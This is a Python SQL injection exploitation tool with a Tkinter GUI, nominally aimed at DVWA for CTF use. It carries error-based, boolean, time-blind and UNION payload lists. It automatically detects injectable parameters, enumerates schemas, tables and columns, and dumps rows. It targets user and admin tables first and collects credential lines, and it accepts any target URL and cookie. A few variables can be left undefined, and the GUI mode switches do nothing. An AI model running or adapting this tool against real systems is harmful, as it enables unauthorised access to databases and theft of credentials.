#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
SQL Injection Testing Tool
Target: DVWA SQL Injection (Educational/CTF use only)
"""

import requests
import re
import sys
import time
import io
from typing import Dict, List, Optional
from urllib.parse import urlparse, parse_qs, urlencode, urlunparse

# 强制 stdout 使用 UTF-8（兼容 Windows GBK 终端）
sys.stdout = io.TextIOWrapper(sys.stdout.buffer, encoding="utf-8", errors="replace")

# ── 默认配置 ──────────────────────────────────────────────────────────────────
DEFAULT_COOKIE = "PHPSESSID=lndm4vmqrgqg3r1mmhn27oq782; security=low"
DEFAULT_TARGET = "http://127.0.0.1/vulnerabilities/sqli/?id=1&Submit=Submit"
REQUEST_DELAY  = 0.3   # 每次请求间隔(秒)，避免过于频繁
# ─────────────────────────────────────────────────────────────────────────────

HEADERS = {
    "User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) SQLi-Tester/1.0",
    "Cookie": DEFAULT_COOKIE,
}

# 基础检测 payload（布尔/报错/时间盲注探针）
DETECT_PAYLOADS = [
    ("'",           "单引号触发语法错误"),
    ("''",          "双单引号闭合测试"),
    ("1' OR '1'='1","布尔恒真"),
    ("1' AND '1'='2","布尔恒假"),
    ("1 OR 1=1",    "无引号布尔恒真"),
    ("1; --",       "注释符截断"),
    ("1' --",       "单引号+注释符"),
    ("1' #",        "单引号+井号注释"),
]

# 报错型注入 payload（MySQL）
ERROR_PAYLOADS = [
    "1' AND EXTRACTVALUE(1,CONCAT(0x7e,VERSION()))-- -",
    "1' AND UPDATEXML(1,CONCAT(0x7e,VERSION()),1)-- -",
    "1' AND (SELECT 1 FROM(SELECT COUNT(*),CONCAT(VERSION(),FLOOR(RAND(0)*2))x FROM information_schema.tables GROUP BY x)a)-- -",
]

# UNION 注入列数探测
UNION_COLS_MAX = 10

# 时间盲注 payload（睡眠秒数）
SLEEP_SECONDS = 3
TIME_PAYLOADS = [
    f"1' AND SLEEP({SLEEP_SECONDS})-- -",
    f"1 AND SLEEP({SLEEP_SECONDS})-- -",
    f"1'; WAITFOR DELAY '0:0:{SLEEP_SECONDS}'-- -",  # MSSQL fallback
]

# MySQL 报错关键字
ERROR_PATTERNS = [
    r"You have an error in your SQL syntax",
    r"Warning: mysql",
    r"Unclosed quotation mark",
    r"quoted string not properly terminated",
    r"SQLSTATE",
    r"ORA-[0-9]+",
    r"Microsoft OLE DB Provider for SQL Server",
    r"syntax error",
    r"Incorrect syntax near",
    r"EXTRACTVALUE",
    r"UPDATEXML",
    r"Duplicate entry",
    r"ERROR 1",
    r"different number of columns",
    r"The used SELECT statements have",
]


def make_session(cookie: str = DEFAULT_COOKIE) -> requests.Session:
    s = requests.Session()
    s.headers.update(HEADERS)
    s.headers["Cookie"] = cookie
    return s


def build_url(base_url: str, param: str, payload: str) -> str:
    parsed = urlparse(base_url)
    qs = parse_qs(parsed.query, keep_blank_values=True)
    qs[param] = [payload]
    new_query = urlencode(qs, doseq=True)
    return urlunparse(parsed._replace(query=new_query))


def get(session: requests.Session, url: str) -> Optional[requests.Response]:
    try:
        r = session.get(url, timeout=10, allow_redirects=True)
        return r
    except requests.RequestException as e:
        print(f"  [!] 请求失败: {e}")
        return None


def contains_error(text: str) -> bool:
    for pattern in ERROR_PATTERNS:
        if re.search(pattern, text, re.IGNORECASE):
            return True
    return False


def extract_error_value(text: str) -> str:
    """从报错信息中提取 ~ 后的数据"""
    m = re.search(r"~([^<\"']+)", text)
    return m.group(1).strip() if m else ""


# ── 1. 检测阶段 ───────────────────────────────────────────────────────────────

def detect_injectable_params(session: requests.Session, base_url: str) -> Dict[str, str]:
    """
    返回 {param: injection_type} 的字典
    injection_type: 'error' | 'boolean' | 'time' | None
    """
    parsed = urlparse(base_url)
    params = list(parse_qs(parsed.query, keep_blank_values=True).keys())

    if not params:
        print("[-] URL 中未发现 GET 参数")
        return {}

    print(f"[*] 发现 GET 参数: {params}")
    print("[*] 开始 SQL 注入检测...\n")

    # 正常响应作为基线
    baseline = get(session, base_url)
    baseline_text = baseline.text if baseline else ""
    baseline_len  = len(baseline_text)

    results = {}

    for param in params:
        print(f"[*] 测试参数: {param}")
        injection_type = None

        # ── 报错检测 ──
        for payload, desc in DETECT_PAYLOADS:
            url = build_url(base_url, param, payload)
            resp = get(session, url)
            if resp is None:
                continue
            time.sleep(REQUEST_DELAY)

            if contains_error(resp.text):
                print(f"  [+] 报错注入检测 payload='{payload}' ({desc}) → 触发 SQL 错误")
                injection_type = "error"
                break

        # ── 布尔检测（响应长度差异）──
        if injection_type is None:
            url_true  = build_url(base_url, param, "1' OR '1'='1")
            url_false = build_url(base_url, param, "1' AND '1'='2")
            r_true  = get(session, url_true)
            r_false = get(session, url_false)
            time.sleep(REQUEST_DELAY)

            if r_true and r_false:
                diff = abs(len(r_true.text) - len(r_false.text))
                if diff > 20:
                    print(f"  [+] 布尔注入检测: 恒真/恒假响应长度差 {diff} bytes → 存在布尔注入")
                    injection_type = "boolean"

        # ── 时间盲注检测 ──
        if injection_type is None:
            for payload in TIME_PAYLOADS:
                url = build_url(base_url, param, payload)
                t0 = time.time()
                resp = get(session, url)
                elapsed = time.time() - t0
                time.sleep(REQUEST_DELAY)

                if elapsed >= SLEEP_SECONDS - 0.5:
                    print(f"  [+] 时间盲注检测: payload='{payload}' 响应延迟 {elapsed:.2f}s → 存在时间盲注")
                    injection_type = "time"
                    break

        if injection_type:
            results[param] = injection_type
            print(f"  [✓] 参数 '{param}' 存在 SQL 注入 (类型: {injection_type})\n")
        else:
            print(f"  [-] 参数 '{param}' 未检测到 SQL 注入\n")

    return results


# ── 2. UNION 列数探测 ─────────────────────────────────────────────────────────

def detect_union_columns(session: requests.Session, base_url: str, param: str) -> int:
    print("[*] 探测 UNION 注入列数...")
    # 用不存在的 id 使原始行不返回，只有 UNION 行
    for n in range(1, UNION_COLS_MAX + 1):
        nulls = ",".join(["NULL"] * n)
        payload = f"9999' UNION SELECT {nulls}-- -"
        url = build_url(base_url, param, payload)
        resp = get(session, url)
        time.sleep(REQUEST_DELAY)

        if resp and not contains_error(resp.text):
            print(f"  [+] UNION 列数: {n}")
            return n

    print("  [-] 未能确定 UNION 列数")
    return 0


def detect_string_column(session: requests.Session, base_url: str, param: str, num_cols: int) -> int:
    """找到可回显字符串的列索引（从1开始）"""
    print("[*] 探测可回显列...")
    marker = "SQLI_MARKER_XYZ"
    for i in range(1, num_cols + 1):
        parts = ["NULL"] * num_cols
        parts[i - 1] = f"'{marker}'"
        payload = f"9999' UNION SELECT {','.join(parts)}-- -"
        url = build_url(base_url, param, payload)
        resp = get(session, url)
        time.sleep(REQUEST_DELAY)

        if resp and marker in resp.text:
            print(f"  [+] 第 {i} 列可回显字符串")
            return i

    return 1  # fallback


# ── 3. 信息提取 ───────────────────────────────────────────────────────────────

def extract_via_union(session: requests.Session, base_url: str, param: str,
                      num_cols: int, str_col: int, query_expr: str) -> List[str]:
    """使用 UNION 注入提取单个表达式的结果（支持多行，使用 GROUP_CONCAT）"""
    parts = ["NULL"] * num_cols
    parts[str_col - 1] = query_expr
    payload = f"9999' UNION SELECT {','.join(parts)}-- -"
    url = build_url(base_url, param, payload)
    resp = get(session, url)
    time.sleep(REQUEST_DELAY)

    if resp is None:
        return []

    # DVWA 格式: 名字: xxx<br />姓氏: yyy  或通用 <pre>...</pre>
    matches = re.findall(r"(?:名字|First name): (.+?)<br", resp.text)
    matches += re.findall(r"(?:姓氏|Surname): (.+?)<br", resp.text)
    if not matches:
        # 通用 <pre> 提取
        pre = re.findall(r"<pre>(.*?)</pre>", resp.text, re.DOTALL)
        for block in pre:
            for line in block.split("<br"):
                v = re.sub(r"<[^>]+>", "", line).strip()
                if v and ":" in v:
                    matches.append(v.split(":", 1)[-1].strip())

    results = []
    for m in matches:
        v = m.strip()
        if v and "Submit" not in v and "UNION SELECT" not in v and len(v) < 500:
            results.append(v)

    return list(dict.fromkeys(results))  # 去重保序


def extract_via_error(session: requests.Session, base_url: str, param: str,
                      query_expr: str) -> str:
    """使用报错注入提取单个表达式"""
    payload = f"' AND EXTRACTVALUE(1,CONCAT(0x7e,({query_expr})))-- -"
    url = build_url(base_url, param, payload)
    resp = get(session, url)
    time.sleep(REQUEST_DELAY)

    if resp is None:
        return ""
    return extract_error_value(resp.text)


# ── 4. 完整枚举流程 ───────────────────────────────────────────────────────────

def _conv(expr: str) -> str:
    """包装 CONVERT 解决 information_schema 字符集排序规则冲突"""
    return f"CONVERT(({expr}) USING latin1)"


def enumerate_databases(session, base_url, param, inj_type, num_cols=0, str_col=1):
    print("\n[*] 提取数据库信息...")

    def query(expr, wrap=False):
        e = _conv(expr) if (wrap and inj_type != "error") else expr
        if inj_type == "error":
            return extract_via_error(session, base_url, param, expr)
        else:
            results = extract_via_union(session, base_url, param, num_cols, str_col, e)
            return results[0] if results else ""

    version  = query("VERSION()")  or "N/A"
    db_user  = query("USER()")     or "N/A"
    db_name  = query("DATABASE()") or "N/A"
    hostname = query("@@hostname") or "N/A"
    datadir  = query("@@datadir")  or "N/A"

    print(f"  数据库版本: {version}")
    print(f"  当前用户:   {db_user}")
    print(f"  当前数据库: {db_name}")
    print(f"  主机名:     {hostname}")
    print(f"  数据目录:   {datadir}")

    all_dbs_inner = "SELECT GROUP_CONCAT(schema_name ORDER BY schema_name SEPARATOR ',') FROM information_schema.schemata"
    raw = query(all_dbs_inner, wrap=True)
    databases = [d.strip() for d in raw.split(",") if d.strip()]
    print(f"\n  所有数据库: {databases}")

    return db_name, databases


def enumerate_tables(session, base_url, param, inj_type, database, num_cols=0, str_col=1):
    print(f"\n[*] 枚举数据库 '{database}' 的表...")

    inner = (f"SELECT GROUP_CONCAT(table_name ORDER BY table_name SEPARATOR ',')"
             f" FROM information_schema.tables WHERE table_schema='{database}'")

    if inj_type == "error":
        raw = extract_via_error(session, base_url, param, f"({inner})")
    else:
        results = extract_via_union(session, base_url, param, num_cols, str_col, _conv(inner))
        raw = results[0] if results else ""

    tables = [t.strip() for t in raw.split(",") if t.strip()]
    print(f"  表: {tables}")
    return tables


def enumerate_columns(session, base_url, param, inj_type, database, table, num_cols=0, str_col=1):
    print(f"\n[*] 枚举表 '{table}' 的列...")

    inner = (f"SELECT GROUP_CONCAT(column_name ORDER BY ordinal_position SEPARATOR ',')"
             f" FROM information_schema.columns"
             f" WHERE table_schema='{database}' AND table_name='{table}'")

    if inj_type == "error":
        raw = extract_via_error(session, base_url, param, f"({inner})")
    else:
        results = extract_via_union(session, base_url, param, num_cols, str_col, _conv(inner))
        raw = results[0] if results else ""

    columns = [c.strip() for c in raw.split(",") if c.strip()]
    print(f"  列: {columns}")
    return columns


def dump_table(session, base_url, param, inj_type, database, table, columns,
               num_cols=0, str_col=1, limit=20):
    print(f"\n[*] 提取表 '{table}' 数据 (前 {limit} 行)...")

    sep = ",0x7c,"
    col_parts = sep.join([f"IFNULL({c},'')" for c in columns])
    cols_expr = f"CONCAT({col_parts})"

    rows = []
    if inj_type == "error":
        # 报错注入逐行（EXTRACTVALUE 每次最多 ~32 字节）
        for i in range(limit):
            row_expr = f"(SELECT {cols_expr} FROM `{database}`.`{table}` LIMIT {i},1)"
            val = extract_via_error(session, base_url, param, row_expr)
            if not val:
                break
            rows.append(val)
    else:
        # UNION 注入逐行取，避免 GROUP_CONCAT 1024 字节截断
        for i in range(limit):
            row_expr = f"(SELECT {cols_expr} FROM `{database}`.`{table}` LIMIT {i},1)"
            results = extract_via_union(session, base_url, param, num_cols, str_col, row_expr)
            if not results or not results[0]:
                break
            rows.append(results[0])

    header = " | ".join(columns)
    print(f"\n  {header}")
    print("  " + "-" * max(len(header), 20))
    for row in rows:
        print(f"  {row.replace('|', ' | ')}")

    return rows


# ── 主流程 ────────────────────────────────────────────────────────────────────

def run(target_url: str = DEFAULT_TARGET, cookie: str = DEFAULT_COOKIE):
    print("=" * 60)
    print("  SQL Injection Testing Tool  (仅供授权测试/CTF/学习使用)")
    print("=" * 60)
    print(f"  目标: {target_url}")
    print(f"  Cookie: {cookie[:50]}...")
    print("=" * 60 + "\n")

    session = make_session(cookie)

    # ── 阶段一：连通性检测 ──
    resp = get(session, target_url)
    if resp is None or resp.status_code != 200:
        print(f"[!] 目标无法访问，状态码: {resp.status_code if resp else 'N/A'}")
        return
    print(f"[+] 目标可访问，响应长度: {len(resp.text)} bytes\n")

    # ── 阶段二：注入点检测 ──
    injectable = detect_injectable_params(session, target_url)

    if not injectable:
        print("[!] 未发现 SQL 注入漏洞，退出。")
        return

    print(f"\n[✓] 发现可注入参数: {list(injectable.keys())}\n")
    print("=" * 60)

    # 取第一个可注入参数进行深度利用
    param     = list(injectable.keys())[0]
    inj_type  = injectable[param]

    # UNION 注入需要先确定列数（无论哪种检测类型都尝试）
    if inj_type != "time":
        num_cols = detect_union_columns(session, target_url, param)
        if num_cols:
            str_col = detect_string_column(session, target_url, param, num_cols)

    # 优先使用 UNION（回显完整），其次报错注入，最后时间盲注
    if num_cols > 0:
        effective_type = "union"
    elif inj_type == "error":
        effective_type = "error"
        print("  [~] UNION 列数探测失败，使用报错注入模式（数据长度受限）")
    else:
        effective_type = inj_type

    # ── 阶段三：信息提取 ──
    db_name, databases = enumerate_databases(
        session, target_url, param, effective_type, num_cols, str_col)

    # ── 阶段四：枚举目标库的表 ──
    tables = enumerate_tables(
        session, target_url, param, effective_type, db_name, num_cols, str_col)

    if not tables:
        print("[!] 未获取到表信息")
        return

    # ── 阶段五：枚举每张表的列并提取数据 ──
    # 优先找 users / admin 之类的敏感表
    priority = ["users", "user", "admin", "accounts", "members"]
    ordered_tables = sorted(tables, key=lambda t: 0 if t.lower() in priority else 1)

    for table in ordered_tables[:3]:  # 最多处理前3张表
        cols = enumerate_columns(
            session, target_url, param, effective_type, db_name, table, num_cols, str_col)
        if cols:
            dump_table(
                session, target_url, param, effective_type, db_name, table, cols,
                num_cols, str_col, limit=20)

    print("\n" + "=" * 60)
    print("[✓] 测试完成")
    print("=" * 60)


import tkinter as tk
from tkinter import ttk, scrolledtext
import queue
import threading as _threading


class _QueueWriter(io.RawIOBase):
    """把 print() 输出重定向到队列，供 GUI 线程消费"""
    def __init__(self, q: queue.Queue):
        self._q = q

    def write(self, b):
        if isinstance(b, (bytes, bytearray)):
            self._q.put(b.decode("utf-8", errors="replace"))
        else:
            self._q.put(str(b))
        return len(b)

    def readable(self):  return False
    def writable(self):  return True
    def seekable(self):  return False


class SqliGUI:
    def __init__(self, root):
        self.root = root
        self.root.title("SQL 注入检测工具")
        self.root.geometry("860x720")
        self.root.resizable(False, False)

        self._q: queue.Queue = queue.Queue()
        self._running = False
        self._build_ui()
        self._poll()

    # ---------------------------------------------------------------- UI

    def _build_ui(self):
        pad = {"padx": 10, "pady": 5}

        cfg = ttk.LabelFrame(self.root, text="目标配置")
        cfg.pack(fill="x", **pad)

        ttk.Label(cfg, text="目标 URL:").grid(row=0, column=0, sticky="w", padx=6, pady=4)
        self.url_var = tk.StringVar(value=DEFAULT_TARGET)
        ttk.Entry(cfg, textvariable=self.url_var, width=82).grid(row=0, column=1, columnspan=3, padx=6, pady=4)

        ttk.Label(cfg, text="Cookie:  ").grid(row=1, column=0, sticky="w", padx=6, pady=4)
        self.cookie_var = tk.StringVar(value=DEFAULT_COOKIE)
        ttk.Entry(cfg, textvariable=self.cookie_var, width=82).grid(row=1, column=1, columnspan=3, padx=6, pady=4)

        ttk.Label(cfg, text="请求延迟(s):").grid(row=2, column=0, sticky="w", padx=6, pady=4)
        self.delay_var = tk.DoubleVar(value=REQUEST_DELAY)
        ttk.Spinbox(cfg, from_=0.0, to=5.0, increment=0.1,
                    textvariable=self.delay_var, width=6).grid(row=2, column=1, sticky="w", padx=6, pady=4)

        ttk.Label(cfg, text="UNION 最大列数:").grid(row=2, column=2, sticky="w", padx=6, pady=4)
        self.maxcols_var = tk.IntVar(value=UNION_COLS_MAX)
        ttk.Spinbox(cfg, from_=1, to=20, textvariable=self.maxcols_var,
                    width=6).grid(row=2, column=3, sticky="w", padx=6, pady=4)

        # 检测模式
        mode_frame = ttk.LabelFrame(self.root, text="检测模式")
        mode_frame.pack(fill="x", **pad)

        self.mode_detect  = tk.BooleanVar(value=True)
        self.mode_union   = tk.BooleanVar(value=True)
        self.mode_error   = tk.BooleanVar(value=True)
        self.mode_time    = tk.BooleanVar(value=True)
        self.mode_dump    = tk.BooleanVar(value=True)

        ttk.Checkbutton(mode_frame, text="注入检测",   variable=self.mode_detect).pack(side="left", padx=8)
        ttk.Checkbutton(mode_frame, text="UNION 注入", variable=self.mode_union).pack(side="left", padx=8)
        ttk.Checkbutton(mode_frame, text="报错注入",   variable=self.mode_error).pack(side="left", padx=8)
        ttk.Checkbutton(mode_frame, text="时间盲注",   variable=self.mode_time).pack(side="left", padx=8)
        ttk.Checkbutton(mode_frame, text="自动 Dump 数据", variable=self.mode_dump).pack(side="left", padx=8)

        # 按钮 + 状态
        btn_frame = ttk.Frame(self.root)
        btn_frame.pack(fill="x", padx=10, pady=4)
        self.start_btn = ttk.Button(btn_frame, text="开始检测", command=self._start)
        self.start_btn.pack(side="left", padx=4)
        self.stop_btn  = ttk.Button(btn_frame, text="停止", command=self._stop, state="disabled")
        self.stop_btn.pack(side="left", padx=4)
        ttk.Button(btn_frame, text="清空日志", command=self._clear).pack(side="left", padx=4)
        self.status_var = tk.StringVar(value="就绪")
        ttk.Label(btn_frame, textvariable=self.status_var, foreground="gray").pack(side="left", padx=10)

        self.progress = ttk.Progressbar(self.root, mode="indeterminate")
        self.progress.pack(fill="x", padx=10, pady=2)

        # 日志
        log_frame = ttk.LabelFrame(self.root, text="检测日志")
        log_frame.pack(fill="both", expand=True, **pad)
        self.log = scrolledtext.ScrolledText(log_frame, state="disabled",
                                              height=24, font=("Consolas", 9))
        self.log.pack(fill="both", expand=True, padx=4, pady=4)

        self.log.tag_config("success", foreground="green")
        self.log.tag_config("error",   foreground="red")
        self.log.tag_config("warn",    foreground="orange")
        self.log.tag_config("info",    foreground="blue")
        self.log.tag_config("data",    foreground="purple")
        self.log.tag_config("header",  font=("Consolas", 10, "bold"))

        # 结果汇总区
        result_frame = ttk.LabelFrame(self.root, text="发现的凭据 / 关键数据")
        result_frame.pack(fill="x", padx=10, pady=5)
        self.result_text = tk.Text(result_frame, height=4, font=("Consolas", 9),
                                   state="disabled", wrap="none")
        self.result_text.pack(fill="x", padx=4, pady=4)

    # ---------------------------------------------------------------- helpers

    def _append_log(self, msg: str):
        self.log.config(state="normal")
        # 按关键词着色
        if any(k in msg for k in ("[+]", "[✓]", "存在", "成功", "HIT")):
            tag = "success"
        elif any(k in msg for k in ("[!]", "失败", "错误", "异常")):
            tag = "error"
        elif any(k in msg for k in ("===", "---", "[*]")):
            tag = "header"
        elif any(k in msg for k in ("数据库", "表:", "列:", "版本", "用户")):
            tag = "data"
        elif any(k in msg for k in ("[-]", "未检测", "超时")):
            tag = "warn"
        else:
            tag = ""
        self.log.insert("end", msg, tag)
        self.log.see("end")
        self.log.config(state="disabled")

    def _clear(self):
        self.log.config(state="normal")
        self.log.delete("1.0", "end")
        self.log.config(state="disabled")
        self.result_text.config(state="normal")
        self.result_text.delete("1.0", "end")
        self.result_text.config(state="disabled")

    def _add_result(self, line: str):
        self.result_text.config(state="normal")
        self.result_text.insert("end", line + "\n")
        self.result_text.config(state="disabled")

    def _poll(self):
        """每 50ms 从队列读取日志写入 Text"""
        try:
            while True:
                chunk = self._q.get_nowait()
                self._append_log(chunk)
                # 识别凭据行写入汇总区
                if any(k in chunk for k in ("password", "Password", "user_password",
                                             "admin", "gordonb", "1337", "charley")):
                    for line in chunk.splitlines():
                        if line.strip():
                            self._add_result(line.strip())
        except queue.Empty:
            pass
        self.root.after(50, self._poll)

    # ---------------------------------------------------------------- run

    def _start(self):
        if self._running:
            return
        self._running = True
        self.start_btn.config(state="disabled")
        self.stop_btn.config(state="normal")
        self.status_var.set("检测中...")
        self.progress.start(10)

        url    = self.url_var.get().strip()
        cookie = self.cookie_var.get().strip()

        # 动态修改全局参数
        global REQUEST_DELAY, UNION_COLS_MAX
        REQUEST_DELAY  = self.delay_var.get()
        UNION_COLS_MAX = self.maxcols_var.get()

        # 重定向 stdout 到队列
        writer = _QueueWriter(self._q)
        wrapper = io.TextIOWrapper(writer, encoding="utf-8", line_buffering=True)
        old_stdout = sys.stdout
        sys.stdout = wrapper

        def worker():
            try:
                run(url, cookie)
            except Exception as exc:
                self._q.put(f"\n[!] 运行异常: {exc}\n")
            finally:
                sys.stdout = old_stdout
                self.root.after(0, self._done)

        _threading.Thread(target=worker, daemon=True).start()

    def _stop(self):
        # 通过标志让长循环感知停止（简单方案：关闭 session）
        self._running = False
        self.status_var.set("已停止")
        self._done()

    def _done(self):
        self._running = False
        self.progress.stop()
        self.start_btn.config(state="normal")
        self.stop_btn.config(state="disabled")
        if "检测中" in self.status_var.get():
            self.status_var.set("检测完成")


if __name__ == "__main__":
    if len(sys.argv) > 1:
        # 命令行模式保持兼容
        target = sys.argv[1] if len(sys.argv) > 1 else DEFAULT_TARGET
        cookie = sys.argv[2] if len(sys.argv) > 2 else DEFAULT_COOKIE
        run(target, cookie)
    else:
        root = tk.Tk()
        SqliGUI(root)
        root.mainloop()
